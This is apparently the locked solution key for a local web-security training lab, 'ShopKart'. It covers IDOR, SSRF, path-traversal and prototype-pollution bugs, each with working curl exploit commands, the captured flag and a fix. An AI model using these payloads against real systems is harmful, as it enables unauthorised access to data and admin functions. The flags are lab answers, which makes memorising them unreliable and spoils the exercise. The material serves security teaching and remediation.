# ShopKart — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution shopkart`.

Start with `bountylab start shopkart` and browse `http://127.0.0.1:18083`.

```powershell
'{"email":"alice@test.local","password":"Alice#2026"}' | Set-Content -Encoding ascii login.json
$alice = (curl.exe -s -X POST http://127.0.0.1:18083/api/login -H "Content-Type: application/json" --data-binary "@login.json" | ConvertFrom-Json).token
```

---

## 1. `idor-orders` (high, CWE-639, 300 points)

**Root cause:** `GET /api/orders/:id` looks the order up by id and never
checks `order.user_id === user.id`.

```powershell
curl.exe -s http://127.0.0.1:18083/api/orders/2 -H "Authorization: Bearer $alice"
```

Bob's refund memo contains:

```
FLAG{1d0r_0rd3rs_l34k_0th3r_us3rs_n0t3s}
```

**Fix:** filter by owner (`WHERE id = $1 AND user_id = $2` / the in-memory
equivalent) and answer 404 on mismatch.

---

## 2. `ssrf-image-proxy` (high, CWE-918, 400 points)

**Root cause:** `/api/fetch` validates only the scheme and then fetches any
URL server-side. The internal metrics service listens on `127.0.0.1:9000`
inside the container.

```powershell
curl.exe -s "http://127.0.0.1:18083/api/fetch?url=http://127.0.0.1:9000/internal/flag"
```

```
FLAG{ssrf_r34ch3s_th3_1nt3rn4l_s3rv1c3}
```

**Fix:** allow-list the hostnames you actually fetch from, resolve the
host and refuse private/loopback/link-local address ranges, and do not
follow redirects blindly.

---

## 3. `path-traversal-files` (high, CWE-22, 350 points)

**Root cause:** `path.join(base, name)` without normalizing/confining the
result. `../secret/flag.txt` climbs out of `files/`.

```powershell
curl.exe -s "http://127.0.0.1:18083/api/files?name=../secret/flag.txt"
```

```
FLAG{p4th_tr4v3rs4l_r34ds_0uts1d3_th3_b4s3_d1r}
```

**Fix:** resolve the final path and verify it is still inside the base
folder (`path.resolve(base, name).startsWith(base + path.sep)`), and serve
files by id from a map instead of by path.

---

## 4. `prototype-pollution-admin` (critical, CWE-1321, 500 points)

**Root cause:** `/api/profile` deep-merges the JSON body into an object.
The `__proto__` key makes the merge recurse into `Object.prototype` and
write `admin = true` there. `/api/admin/flag` checks `options.admin` on a
fresh object, which now inherits it.

```powershell
'{"__proto__":{"admin":true}}' | Set-Content -Encoding ascii pollute.json
curl.exe -s -X POST http://127.0.0.1:18083/api/profile -H "Content-Type: application/json" --data-binary "@pollute.json"
curl.exe -s http://127.0.0.1:18083/api/admin/flag
```

```
FLAG{pr0t0typ3_p0llut10n_3sc4l4t3s_t0_4dm1n}
```

**Fix:** reject `__proto__`, `constructor` and `prototype` keys in merges,
or use a merge that only copies own keys into a null-prototype object
(`Object.create(null)`).
